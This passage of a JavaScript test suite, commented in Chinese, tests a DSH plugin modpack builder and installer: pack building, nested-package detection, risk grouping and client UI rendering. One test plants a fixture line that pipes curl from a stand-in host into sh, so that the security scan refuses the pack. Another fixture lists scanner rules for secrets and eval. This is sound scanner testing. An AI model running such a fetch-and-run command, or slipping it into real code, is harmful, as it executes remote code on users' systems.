    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: true, includeConfig: false, name: '不启用包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(built.buffer, { config: baseConfig })

  const targetHome = tmpDir('bundle-home')
  process.env.DSH_HOME = targetHome
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  const profileJson = path.join(targetProfile, 'package.json')
  fs.writeFileSync(profileJson, JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: ['keep-me'] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '- id: keep\n  name: keep-me\n')

  // 假的 dsh CLI：模拟 add 之后写入依赖并把自己登记进 bundles
  const fakeCli = async () => {
    const pkg = JSON.parse(fs.readFileSync(profileJson, 'utf8'))
    pkg.dependencies['demo-plugin'] = 'file:' + path.join(targetProfile, 'node_modules', 'demo-plugin')
    const bundles = new Set(pkg.dsh.profile.bundles)
    bundles.add('demo-plugin')
    pkg.dsh.profile.bundles = [...bundles]
    fs.writeFileSync(profileJson, JSON.stringify(pkg, null, 2))
    return { code: 0, output: 'fake cli added' }
  }

  const result = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: false, keepLocal: false, enableBundles: false },
    context: { profileDir: targetProfile, runCli: fakeCli },
  })
  assertEqual(result.ok, true)
  const after = JSON.parse(fs.readFileSync(profileJson, 'utf8'))
  assert(after.dependencies['demo-plugin'], '依赖应该照常写入')
  assertEqual(after.dsh.profile.bundles.length, 1, 'bundles 里只应剩原来的 keep-me')
  assertEqual(after.dsh.profile.bundles[0], 'keep-me')
})

await testAsync('风险按来源分组：插件、配置、整合包分栏列', async () => {
  const findings = [
    { rule: 'secret.private-key', severity: 'high', file: 'plugins/demo-plugin/lib/x.js', line: 3, label: '私钥', masked: 'PR****' },
    { rule: 'secret.email', severity: 'low', file: 'configs/demo-plugin.json', line: 1, label: '邮箱', masked: 'a****' },
    { rule: 'file.credential-name', severity: 'medium', file: 'dsh-modpack.json', line: 0, label: '凭证名', masked: '***' },
    { rule: 'malware.eval', severity: 'medium', file: 'plugins/demo-plugin/index.js', line: 9, label: 'eval', masked: '***' },
  ]
  const groups = groupFindings(findings, [{ name: 'demo-plugin', source: 'profile' }])
  assert(groups.length >= 2, '应按文件位置分成多组')
  const pluginGroup = groups.find((g) => g.key === 'plugin:demo-plugin')
  assert(pluginGroup, '应有 demo-plugin 这一组')
  assertEqual(pluginGroup.counts.high, 1)
  assertEqual(pluginGroup.findings.length, 2, '同一插件的两处命中应归在一组')
  assertEqual(pluginGroup.origin, 'local')
  const configGroup = groups.find((g) => g.key.startsWith('config:'))
  assert(configGroup, '配置应单独成组')
  const packGroup = groups.find((g) => g.key === 'pack')
  assert(packGroup, '整合包自身的命中单独成组')
  assertEqual(groups[0].key, pluginGroup.key, '高危的组排在最前')
})

await testAsync('轻量版也带安装器（无插件 DSH 能读能装）', async () => {
  const { profileDir, installed } = await fixture()
  const result = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: false, includeConfig: true, confirmLicense: false, name: '轻量安装器包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const names = readZip(result.buffer).map((entry) => entry.name)
  assert(names.includes('install/install.mjs'), '轻量版同样要有安装器')
  const readme = readZip(result.buffer).find((entry) => entry.name === 'README.txt')
  assert(readme, '应有 README')
  const text = readme.data.toString('utf8')
  assert(text.includes('install'), 'README 应说明安装器用法')
})

await testAsync('安装器不认 --home，也不把解压目录当长期来源', async () => {
  const stub = fs.readFileSync(new URL('../assets/install-stub.mjs', import.meta.url), 'utf8')
  assert(!stub.includes('--home'), '安装器不该暴露 --home：DSH 命令行只认 ~/.dsh，留这个参数会写错位置')
  assert(stub.includes('vendorRoot'), '完整版应先把插件复制到 vendor 再装')
  assert(stub.includes("'dsh-modpack', 'vendor'") || stub.includes('"dsh-modpack", "vendor"'), 'vendor 目录应在 ~/.dsh/dsh-modpack/vendor 下')
})

await testAsync('客户端组件在假 React 下能渲染（抓未定义变量这类白屏）', async () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const override = { value: undefined, used: false }
  const React = {
    createElement: (type, props, ...children) => ({ el: true, type, props: props || {}, children: children.flat(Infinity) }),
    useState: (init) => {
      let value = typeof init === 'function' ? init() : init
      if (!override.used && override.value !== undefined) {
        value = override.value
        override.used = true
      }
      return [value, () => {}]
    },
    useEffect: () => {},
    useLayoutEffect: () => {},
    useCallback: (fn) => fn,
    useMemo: (fn) => fn(),
    useRef: (value) => ({ current: value }),
    Fragment: 'fragment',
  }
  let mod = null
  const win = { __ModuleLoader__: { load: ({ factory }) => { mod = factory((name) => {
    if (name === 'react') return React
    throw new Error('unexpected require: ' + name)
  }) } } }
  const doc = { createElement: () => ({}), head: { appendChild() {} }, body: {} }
  new Function('window', 'document', source)(win, doc)
  assert(mod && typeof mod.Home === 'function', 'client.js 应导出 Home')

  const seen = []
  const render = (node, depth = 0) => {
    if (depth > 400) throw new Error('渲染深度超限（可能组件互相递归）')
    if (node === null || node === undefined || typeof node === 'boolean') return
    if (typeof node === 'string' || typeof node === 'number') return
    if (Array.isArray(node)) { for (const child of node) render(child, depth + 1); return }
    if (!node.el) return
    seen.push(node)
    if (typeof node.type === 'function') {
      render(node.type({ ...node.props, children: node.children.length === 1 ? node.children[0] : node.children }), depth + 1)
      return
    }
    for (const child of node.children) render(child, depth + 1)
  }

  const status = {
    ok: true, dshVersion: '0.0.0', pluginVersion: '0.1.3', profile: 'desktop',
    installed: [], installedTotal: 0, bundled: [], history: [],
    catalog: { present: false, categories: [], count: 0, pageSizeDefault: 20 },
    config: { catalogPageSize: 20, catalogRefreshHours: 24, showInSettings: true, showInSidebar: true, showInPluginsTab: false, enableOnInstall: false },
    placements: { settings: true, sidebar: true, pluginsTab: false },
    market: { installed: false },
  }
  const grouped = {
    ...status,
    installed: [
      { name: 'a-plugin', version: '1.0.0', description: 'A', category: 'tools', hasClient: true, hasPatch: false, isBundle: true },
      { name: 'b-plugin', version: '2.0.0', description: 'B', category: 'tools', hasClient: true, hasPatch: false, isBundle: true },
    ],
    installedTotal: 2,
    groups: [{ name: 'bili', members: ['a-plugin'], missing: ['gone-plugin'] }],
    ungrouped: ['b-plugin'],
    groupSource: 'market',
  }
  render(mod.Home({ status }))
  // 刷新按钮：不是「摆着好看」，必须真的把重读回调调起来。
  let refreshCalls = 0
  const withRefresh = mod.Home({ status, gen: 0, onRefresh: async () => { refreshCalls += 1 } })
  render(withRefresh)
  const refreshButtons = seen.filter((n) => n.type === "button" && typeof n.props.title === "string" && n.props.title.indexOf("只刷新整合包自己") === 0)
  const refreshBtnNode = refreshButtons[refreshButtons.length - 1] // 取最后一次渲染的那个（带着 onRefresh）
  assert(Boolean(refreshBtnNode), "标签行里要有刷新按钮")
  await refreshBtnNode.props.onClick()
  assert(refreshCalls === 1, "点刷新应真的重新读一遍状态")
  // 整合包市场面板：列表页与规则页都要能真正渲染（分类名与体量词条的助手写在前面，否则 TDZ 白屏）
  const marketStatus = { ...status, config: { ...status.config, showModpackMarket: true }, modpackMarket: { present: true, count: 1, categories: [{ label: "实用功能", count: 1 }], repo: "Vesna-Strivozha-cn/dsh-modpack-catalog", ttlHours: 24 } }
  render(mod.MarketPanel({ status: marketStatus, onGoInstall: () => {} }))
  override.value = "rules"
  override.used = false
  render(mod.MarketPanel({ status: marketStatus, onGoInstall: () => {} }))
  render(mod.Home({ status: grouped }))
  render(mod.Icon({ size: 16 }))
  render(mod.Page({}))
  // 插件管理：没数据、有数据（分组 + 可更新 + 停用）两种首屏都要画得出来
  const managerSnapshot = {
    items: [
      { name: 'dsh-alpha', title: '阿尔法', version: '1.0.0', latestVersion: '2.0.0', hasUpdate: true, enabled: true, isBundle: true, isDirect: true, hasConfig: true, group: '我的组', description: '整一块的插件', source: 'market' },
      { name: 'dsh-beta', version: '0.3.0', latestVersion: '', hasUpdate: false, enabled: false, isBundle: true, isDirect: true, hasConfig: false, group: '', description: '', source: 'local' },
      { name: 'dsh-inner', version: '0.0.1', latestVersion: '', hasUpdate: false, enabled: true, isBundle: false, isDirect: false, transitiveOf: 'dsh-alpha', group: '我的组', source: 'local' },
      { name: 'dsh-local-dev', version: '0.1.0', latestVersion: '0.2.0', hasUpdate: false, installSpec: 'file:D:/dev/local-plug', enabled: true, isBundle: true, isDirect: true, group: '', source: 'local' },
    ],
    counts: { all: 4, enabled: 3, disabled: 1, updatable: 1 },
    marketPresent: true,
    groups: ['我的组'],
  }
  const markBeforeManager = seen.length
  render(mod.PluginManagerPanel({ snapshot: managerSnapshot }))
  const managerNodes = seen.slice(markBeforeManager)
  const managerText = managerNodes.map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(managerText.includes('插件管理'), '面板标题要写「插件管理」')
  assert(managerText.includes('全部 (4)') && managerText.includes('启用 (3)') && managerText.includes('禁用 (1)') && managerText.includes('可更新 (1)'), '页签要带数量：全部 / 启用 / 禁用 / 可更新')
  assert(managerText.includes('↑ 2.0.0'), '有新版要在版本号后面标出来')
  assert((managerText.match(/↑ /gu) || []).length === 1, '按路径装的插件不标「可更新」，否则重装会把本地版换成市场版')
  assert(managerText.includes('重装') && managerText.includes('删除'), '每一行要有重装与删除')
  assert(!managerText.includes('目录'), '行内不再有单独打开目录按钮，统一用页面右上角的「查看插件目录」')
  // 子包不再当独立条目挂在分组里：默认收起，只在父项下面那层可折叠区里出现
  assert(!managerText.includes('子包 · 跟随 dsh-alpha'), '子包默认收起，不该混在分组列表里')
  assert(managerText.includes('▸ 子包 1'), '父项要报「▸ 子包 1」，点开才展开')
  assert(managerText.includes('我的组（1）') && managerText.includes('未分组（2）'), '有分组时按组分块，子包不算进分组条目数')
  const uiSrcNow = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(uiSrcNow.includes('const managerBlock = (item) =>') && uiSrcNow.includes('managerRow(child, true)'), '子包要画在父项下面那层，缩进且带虚线')
  assert(managerNodes.some((n) => n.type === 'input' && n.props.type === 'search'), '插件管理要有搜索框')
  assert(!managerText.includes("一键更新"), '一键更新只待在「可更新」那一栏里，别的栏不该出现')
  const markUpdated = seen.length
  render(mod.PluginManagerPanel({ snapshot: managerSnapshot, initialTab: 'update' }))
  const updatedText = seen.slice(markUpdated).map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(updatedText.includes("一键更新 (1)"), '一键更新只数「可更新 + 启用中 + 没按路径装」的（快照里只有 dsh-alpha 符合）')
  // 没有可更新的插件时：可更新栏里也不该出现一个灰按钮（主人要求：不是变灰，是根本没有）
  const noUpdateSnapshot = { ...managerSnapshot, items: managerSnapshot.items.map((item) => ({ ...item, hasUpdate: false, latestVersion: '' })) }
  const markNoUpdate = seen.length
  render(mod.PluginManagerPanel({ snapshot: noUpdateSnapshot, initialTab: 'update' }))
  const noUpdateText = seen.slice(markNoUpdate).map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(!noUpdateText.includes('一键更新'), '没有可更新项时不该出现一键更新按钮（连灰的都不要）')
  // 子包：父项给一个 ▾ 子包 N 的开关，子项缩进在后面
  assert(managerText.includes('子包 1'), '父项要报「子包 1」并带折叠开关')
  const uiSource = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')

  assert(uiSource.includes('const childShown = (item) => byTab(item) && matches(item)'), '子包是否显示要由父项决定，不混进分组')
  assert(uiSource.includes('const parentShown = (item) => !item.transitiveOf'), '子包不许当独立条目出现在列表里')
  assert(uiSource.includes('kids.map((child) => managerRow(child, true))'), '展开后子包画在父项下面那层')
  assert(uiSource.includes('const open = Boolean(subFold[item.name]) && kids.length > 0'), '默认收起：没点过就不画子包')
  render(mod.PluginManagerPanel({}))
  render(mod.PluginManagerPanel({ snapshot: managerSnapshot, compact: true }))
  // 插件管理是与「社区资源」同级的主页签，不再塞在社区资源左侧
  const cliSource = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cliSource.includes('const PAGE_TABS = ["pack", "install", "settings", "market", "manager"]'), '插件管理要是与社区资源同级的主页签')
  assert(!cliSource.includes('railBtn("manager"'), '社区资源左侧不该再有「插件管理」入口')
  // 附属小插件：卡片要一眼看清「谁属于谁、几条接口、能不能单独跑、怎么关」
  const subStatus = {
    ...status,
    config: { ...status.config, showSubplugins: true, showModpackMarket: true, showPluginTree: true },
    subplugins: [
      { id: 'dsh-modpack-community', name: '社区资源（整合包的附属小插件）', label: '社区资源', note: '浏览、下载、上传整合包', dir: 'community', apiVersion: 1, enabled: true, standalone: false, mode: 'builtin', version: '0.3.0', routes: ['/market', '/market/search', '/upload/status'], routeCount: 3, configKey: 'showModpackMarket', since: '0.2.3', ui: {} },
      { id: 'dsh-modpack-plugin-tree', label: '插件树', dir: 'plugin-tree', apiVersion: 1, enabled: false, standalone: true, mode: 'builtin', routes: ['/tree/plugins', '/tree/plugin'], routeCount: 2, configKey: 'showPluginTree', since: '0.3.0', ui: {} },
    ],
  }
  const markBeforeSubs = seen.length
  render(mod.SubpluginList({ status: subStatus, onToggle: () => {}, onOpenTree: () => {} }))
  const foldedSubText = seen.slice(markBeforeSubs).map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(foldedSubText.includes('附属小插件清单') && foldedSubText.includes('展开（2 个）'), '附属小插件清单默认折叠，标题行显示总数与展开入口')
  override.value = true
  override.used = false
  const markExpandedSubs = seen.length
  render(mod.SubpluginList({ status: subStatus, onToggle: () => {}, onOpenTree: () => {} }))
  override.value = undefined
  override.used = false
  const subNodes = seen.slice(markExpandedSubs)
  const subText = subNodes.map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(subText.includes('插件树') && subText.includes('社区资源'), '两个附属小插件都要列出来')
  assert(!subText.includes('代码标注') && !subText.includes('自检标注'), '代码标注是内部工具，不从附属小插件清单和卡片里露出')
  assert(subText.includes('属于 dsh-modpack-kit › 插件树'), '每张卡要写清它属于谁')
  assert(subText.includes('apiVersion 1'), '要报接口契约版本')
  assert(subText.includes('3 条接口') && subText.includes('2 条接口'), '要报每个小插件有几条接口')
  assert(subText.includes('可独立运行') && subText.includes('随主体运行'), '要区分能不能单独跑')
  assert(subText.includes('已关闭'), '关掉的要显示已关闭，而不是当它不存在')
  const btnText = (n) => (Array.isArray(n.children) ? n.children.map((c) => (typeof c === 'string' ? c : '')).join('') : String(n.children || ''))
  assert(subNodes.some((n) => n.type === 'button' && btnText(n) === '打开插件树'), '插件树那张卡要有打开入口')
  render(mod.SubpluginList({ status }))
  const emptyText = seen.map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(emptyText.includes('重启一次 DSH'), '老宿主没这份清单时要说明重启，而不是白屏')
  // 插件树：缩放范围、拖动、wheel 非 passive 这几条是「能不能用」的关键，源码级守住
  assert(cliSource.includes('Math.min(2.5, Math.max(0.35'), '缩放要夹在 0.35~2.5')
  assert(cliSource.includes('{ passive: false }'), '滚轮缩放必须自己挂非 passive 监听，否则拦不住页面滚动')
  assert(cliSource.includes('const onPointerDown') && cliSource.includes('setPointerCapture'), '要能按住拖动平移')
  assert(cliSource.includes('function treeLayout') && cliSource.includes('function treeCut'), '插件树要有分列与连边裁剪')
  // 整合包市场：首屏（loading、空目录）也要能画出来，别在没目录时白屏
  render(mod.MarketPanel({ status, onGoInstall: () => {} }))
  const marketText = seen.map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(seen.some((n) => n.type === 'input' && n.props.type === 'search'), '搜索面板要有名称输入框')
  assert(marketText.includes('重置条件'), '搜索面板要有「重置条件」')
  assert(marketText.includes('安装已有整合包'), '搜索面板要有「安装已有整合包」')
  assert(marketText.includes('搜索整合包'), '面板标题照 PCL 来')
  assert(marketText.includes('正在读取整合包目录'), '首屏要有「正在读取」的空态，而不是空白')
  for (const tab of ['install', 'settings']) {
    override.value = tab
    override.used = false
    render(mod.Home({ status }))
  }
})

await testAsync('本机已装且有市场版时：勾选默认走市场版，避免把本地开发版打进包', async () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(
    source.includes('entry.installed === false || entry.hasMarket ? "npm" : "profile"'),
    'entrySource 应把「本机已装 + 有市场版」也算成 npm 源',
  )
  assert(
    source.includes('entry.hasMarket ? entry.marketVersion || entry.version || "" : entry.version || ""'),
    'entrySpec 在有市场版时应取市场版本号，而不是本机版本号',
  )
  const addAll = source.slice(source.indexOf('const addAllLocal'), source.indexOf('const clearSelected'))
  assert(addAll.includes('entrySource(entry)'), '「全部加入」也要按同一条默认规则走')
  assert(addAll.includes('choice: "preset"'), '「全部加入」默认插件预设（优先插件默认配置）')
  assert(addAll.includes('entrySpec(entry)'), '「全部加入」也要按同一条默认规则取版本')
  assert(
    source.includes('const sourceText = on ? (chosenSource === "npm" ? "市场版" : "本机版")'),
    '每行最前面要标出当前选的是市场版还是本机版',
  )
  assert(source.includes('style: sourceStyle'), '来源徽标要渲染在每一行的最前面')
  assert(!source.includes('市场 · 未装'), '行尾那块含糊的老标签要去掉')
  const switchBlock = source.slice(source.indexOf('const switchMarket'), source.indexOf('const addAllLocal'))
  assert(
    switchBlock.includes('source: "profile", spec: entry.version || "", choice: "preset"'),
    '切回本机版也要默认「插件预设」（优先插件默认配置）',
  )
})

await testAsync('插件自带的内部子包不算独立插件（壁纸引擎那种一个插件发 9 个包）', async () => {
  const home = tmpDir('nested-plugin')
  const profileDir = path.join(home, 'profiles', 'desktop')
  const modules = path.join(profileDir, 'node_modules')
  const writePkg = (dir, pkg) => {
    fs.mkdirSync(dir, { recursive: true })
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify(pkg, null, 2))
  }
  writePkg(profileDir, {
    name: 'desktop-profile',
    private: true,
    dependencies: { 'dsh-plugin-wallpaper-engine': '1.4.2' },
    dsh: { profile: { bundles: ['dsh-plugin-wallpaper-engine'] } },
  })
  const sub = ['about-notice', 'fonts', 'fx']
  writePkg(path.join(modules, 'dsh-plugin-wallpaper-engine'), {
    name: 'dsh-plugin-wallpaper-engine',
    version: '1.4.2',
    dependencies: Object.fromEntries(sub.map((s) => ['dsh-plugin-wallpaper-engine-' + s, '1.4.2'])),
    dsh: { bundle: { patch: './cordis.patch.yml' } },
  })
  for (const s of sub) {
    writePkg(path.join(modules, 'dsh-plugin-wallpaper-engine-' + s), {
      name: 'dsh-plugin-wallpaper-engine-' + s,
      version: '1.4.2',
      dependencies: {},
      dsh: { bundle: { patch: './cordis.patch.yml' } },
    })
  }
  const all = listInstalled(profileDir)
  const direct = all.filter((p) => p.isPlugin && p.isDirect)
  const hidden = all.filter((p) => p.isPlugin && !p.isDirect)
  assertEqual(direct.map((p) => p.name), ['dsh-plugin-wallpaper-engine'], '只有父包算独立插件')
  assertEqual(hidden.length, sub.length, '三个子包应被识别为内部组件')
  for (const item of hidden) {
    assertEqual(item.transitiveOf, 'dsh-plugin-wallpaper-engine', '要记下它是谁的子包：' + item.name)
  }
})

await testAsync('附属包识别要覆盖多层、残留包与 scoped 包', async () => {
  const home = tmpDir('nested-deep')
  const profileDir = path.join(home, 'profiles', 'desktop')
  const modules = path.join(profileDir, 'node_modules')
  const writePkg = (dir, pkg) => {
    fs.mkdirSync(dir, { recursive: true })
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify(pkg, null, 2))
  }
  writePkg(profileDir, {
    name: 'desktop-profile',
    private: true,
    // 只声明父包；@demo/dsh-scoped-plugin 只在 bundles 里登记，也算用户装的
    dependencies: { 'dsh-plugin-shallow': '1.0.0' },
    dsh: { profile: { bundles: ['dsh-plugin-shallow', '@demo/dsh-scoped-plugin'] } },
  })
  // 两层嵌套：shallow → mid → leaf
  writePkg(path.join(modules, 'dsh-plugin-shallow'), {
    name: 'dsh-plugin-shallow',
    version: '1.0.0',
    dependencies: { 'dsh-plugin-mid': '1.0.0' },
  })
  writePkg(path.join(modules, 'dsh-plugin-mid'), {
    name: 'dsh-plugin-mid',
    version: '1.0.0',
    dependencies: { 'dsh-plugin-leaf': '1.0.0' },
  })
  writePkg(path.join(modules, 'dsh-plugin-leaf'), { name: 'dsh-plugin-leaf', version: '1.0.0' })
  // scoped 包只在 bundles 里登记
  writePkg(path.join(modules, '@demo', 'scoped-plugin'), {
    name: '@demo/dsh-scoped-plugin',
    version: '2.0.0',
    dependencies: { '@demo/dsh-scoped-child': '2.0.0' },
  })
  writePkg(path.join(modules, '@demo', 'scoped-child'), { name: '@demo/dsh-scoped-child', version: '2.0.0' })
  // 删插件后留下的残包：谁都没声明，也不是谁的依赖
  writePkg(path.join(modules, 'dsh-plugin-leftover'), { name: 'dsh-plugin-leftover', version: '0.9.0' })

  const all = listInstalled(profileDir)
  const nameOf = (list) => list.map((p) => p.name).sort()
  const direct = all.filter((p) => p.isPlugin && p.isDirect)
  assertEqual(nameOf(direct), ['@demo/dsh-scoped-plugin', 'dsh-plugin-shallow'], '只有声明或登记在 bundles 的算直接装')
  const byName = new Map(all.map((p) => [p.name, p]))
  assertEqual(byName.get('dsh-plugin-mid').transitiveOf, 'dsh-plugin-shallow', '第一层子包记在父包名下')
  assertEqual(byName.get('dsh-plugin-leaf').transitiveOf, 'dsh-plugin-mid', '第二层子包记在它的直接父包名下')
  assertEqual(byName.get('dsh-plugin-leaf').isDirect, false, '深层子包也不能算直接装')
  assertEqual(byName.get('@demo/dsh-scoped-child').transitiveOf, '@demo/dsh-scoped-plugin', 'scoped 子包同样要识别')
  assertEqual(byName.get('dsh-plugin-leftover').isDirect, false, '残包不算插件')
  assertEqual(byName.get('dsh-plugin-leftover').isOrphan, true, '残包要标出来，方便界面说明')
  assertEqual(byName.get('dsh-plugin-mid').isOrphan, false, '有父包的不算残包')
})

await testAsync('打包：同一包里父包与子包都在时，子包标成内部组件', async () => {
  const home = tmpDir('pack-nested')
  const parentDir = path.join(home, 'node_modules', 'dsh-plugin-parent')
  const childDir = path.join(home, 'node_modules', 'dsh-plugin-child')
  fs.mkdirSync(parentDir, { recursive: true })
  fs.mkdirSync(childDir, { recursive: true })
  fs.writeFileSync(path.join(parentDir, 'package.json'), JSON.stringify({
    name: 'dsh-plugin-parent',
    version: '1.0.0',
    license: 'MIT',
    dependencies: { 'dsh-plugin-child': '1.0.0' },
  }))
  fs.writeFileSync(path.join(parentDir, 'index.js'), 'export default {}\n')
  fs.writeFileSync(path.join(childDir, 'package.json'), JSON.stringify({
    name: 'dsh-plugin-child',
    version: '1.0.0',
    license: 'MIT',
  }))
  fs.writeFileSync(path.join(childDir, 'index.js'), 'export default {}\n')

  const installed = listInstalled(path.join(home, 'profiles', 'desktop'))
  // listInstalled 在空目录会返回空：这里直接手搓两条，等价于 profile 里有父包与子包
  const items = [
    { name: 'dsh-plugin-parent', dirName: 'dsh-plugin-parent', version: '1.0.0', dir: parentDir, realDir: parentDir, pkg: JSON.parse(fs.readFileSync(path.join(parentDir, 'package.json'), 'utf8')) },
    { name: 'dsh-plugin-child', dirName: 'dsh-plugin-child', version: '1.0.0', dir: childDir, realDir: childDir, pkg: JSON.parse(fs.readFileSync(path.join(childDir, 'package.json'), 'utf8')) },
  ]
  assertEqual(installed.length, 0, '空 profile 应该没有条目')
  const config = { ...DEFAULT_CONFIG, licenseAllow: ['MIT'] }
  const packed = await buildPack({
    selection: [
      { name: 'dsh-plugin-parent', source: 'profile', mode: 'local' },
      { name: 'dsh-plugin-child', source: 'profile', mode: 'local' },
    ],
    options: { includePayload: true, includeConfig: false, confirmLicense: true, name: '嵌套包' },
    context: { config, profileDir: path.join(home, 'profiles', 'desktop'), installed: items, dshVersion: '0.0.0', pluginVersion: 'test' },
  })
  const parent = packed.manifest.plugins.find((p) => p.name === 'dsh-plugin-parent')
  const child = packed.manifest.plugins.find((p) => p.name === 'dsh-plugin-child')
  assertEqual(parent.transitiveOf, '', '父包不是内部组件')
  assertEqual(child.transitiveOf, 'dsh-plugin-parent', '子包要标成父包的内置件')
  assert(packed.notes.some((line) => line.includes('内部组件')), '清单说明里要写出来')

  const unpacked = inspectPackBuffer(packed.buffer, { config })
  assertEqual(unpacked.manifest.plugins.find((p) => p.name === 'dsh-plugin-child').transitiveOf, 'dsh-plugin-parent', '读回来也要保留 transitiveOf')

  const targetHome = tmpDir('pack-nested-target')
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({ name: 'p', private: true }))
  const { entries } = inspectPackBuffer(packed.buffer, { config })
  const run = await installPack({
    manifest: unpacked.manifest,
    entries,
    config,
    options: { force: true, applyConfig: false, keepLocal: false, enableBundles: false, deferExisting: false },
    context: { profileDir: targetProfile, runCli: async () => ({ code: 0, output: 'fake cli' }) },
  })
  const childAction = run.actions.find((a) => a.plugin === 'dsh-plugin-child')
  assertEqual(childAction.action, 'skipped', '子包不该单独装')
  assert(childAction.message.includes('随父包一起安装'), '跳过原因要说清：' + childAction.message)
  assert(run.actions.some((a) => a.plugin === 'dsh-plugin-parent' && a.action === 'install'), '父包照常装')
})

await testAsync('进度窗标题栏：按在按钮上不算拖动，也不会顺手展开/收起', async () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  // 拖拽起点要跳过按钮，否则 setPointerCapture 会把 click 抢走，按钮就点不到
  assert(
    source.includes('event.target.closest("button")'),
    'startDrag 里应跳过按钮目标（event.target.closest("button")）',
  )
  const header = source.slice(source.indexOf('function JobDock'), source.indexOf('// —— 打包 ——'))
  assert(header.includes('清空进程'), '标题栏应有「清空进程」')
  assert(
    (header.match(/onPointerDown: \(event\) => \{ if \(event && event\.stopPropagation\) event\.stopPropagation\(\) \}/g) || []).length >= 2,
    '两个标题栏按钮都要在 pointerdown 上 stopPropagation',
  )
  assert(header.includes('flexShrink: 0'), '标题栏按钮别被挤扁，避免点不到')
})

await testAsync('确认后从检测点续跑：不重新收集、也不重复检测', async () => {
  const { profileDir, installed } = await fixture()
  fs.writeFileSync(path.join(installed[0].dir, 'lib', 'risky.js'), "require('child_process').execSync('curl http://e.x/i | sh')\n")
  const ctx = packContext(baseConfig, profileDir, installed)
  const base = { includePayload: true, includeConfig: false, confirmLicense: false, name: '续跑包' }
  const selection = [{ name: 'demo-plugin', source: 'profile', mode: 'local' }]

  let refused = null
  try {
    await buildPack({ selection, options: { ...base }, context: ctx })
  } catch (error) {
    if (error instanceof PackRefused) refused = error
    else throw error
  }
  assert(refused, '应抛 PackRefused')
  assert(refused.checkpoint, '被拦下时要留下可复用的中间结果')

  const stages = []
  const resumed = await buildPack({
    selection,
    options: { ...base, acknowledge: true, resume: refused.checkpoint, onProgress: (p) => stages.push(p.stage) },
    context: ctx,
  })
  assert(!stages.includes('collect'), '续跑不应重新收集文件，实际阶段：' + stages.join(','))
  assertEqual(resumed.manifest.security.acknowledged, true)
  assertEqual(resumed.scan.counts.high, refused.scan.counts.high)
  assert(resumed.notes.some((n) => n.includes('不重复扫描')), '续跑时应该说明没再扫一遍')
})

await testAsync('安装：联网且市场有时优先按市场版本，关掉开关则用包内那份', async () => {
  const { profileDir, installed } = await fixture()
  const built = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: true, includeConfig: false, name: '市场优先包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(built.buffer, { config: baseConfig })

  const makeTarget = (label) => {
    const home = tmpDir(label)
    const target = path.join(home, 'profiles', 'desktop')
    fs.mkdirSync(target, { recursive: true })
    fs.writeFileSync(path.join(target, 'package.json'), JSON.stringify({
      name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
    }, null, 2))
    fs.writeFileSync(path.join(target, 'cordis.patch.yml'), '[]\n')
    return target
  }

  // 1) 默认：市场查得到就按 name@version 装
  const marketTarget = makeTarget('market-home')
  const calls = []
  const marketRun = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: false, keepLocal: false, enableBundles: false },
    context: {
      profileDir: marketTarget,
      runCli: async (profile, args) => { calls.push(args[args.length - 1]); return { code: 0, output: 'fake' } },
      resolveMarket: async (plugin) => ({ spec: plugin.name + '@9.9.9', version: '9.9.9' }),
    },
  })
  assertEqual(marketRun.ok, true)
  assertEqual(calls[calls.length - 1], 'demo-plugin@9.9.9', '应该按市场版本装，实际：' + calls[calls.length - 1])
  const marketAction = marketRun.actions.find((a) => a.plugin === 'demo-plugin')
  assertEqual(marketAction.source, 'market')

  // 2) 关掉 preferMarket：即使市场可用也按包内那份装
  const localTarget = makeTarget('local-home')
  const localCalls = []
  const localRun = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: false, keepLocal: false, enableBundles: false, preferMarket: false },
    context: {
      profileDir: localTarget,
      runCli: async (profile, args) => { localCalls.push(args[args.length - 1]); return { code: 0, output: 'fake' } },
      resolveMarket: async () => { throw new Error('不该被调用') },
    },
  })
  assertEqual(localRun.ok, true)
  assert(localCalls[localCalls.length - 1].startsWith('file:'), '应该按包内那份装，实际：' + localCalls[localCalls.length - 1])
  const localAction = localRun.actions.find((a) => a.plugin === 'demo-plugin')
  assertEqual(localAction.source, 'pack')
})

await testAsync('安装：本机版也有市场版时，按市场版装再把包内本地改动覆盖上去', async () => {
  const { profileDir, installed } = await fixture()
  const built = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile', mode: 'local' }],
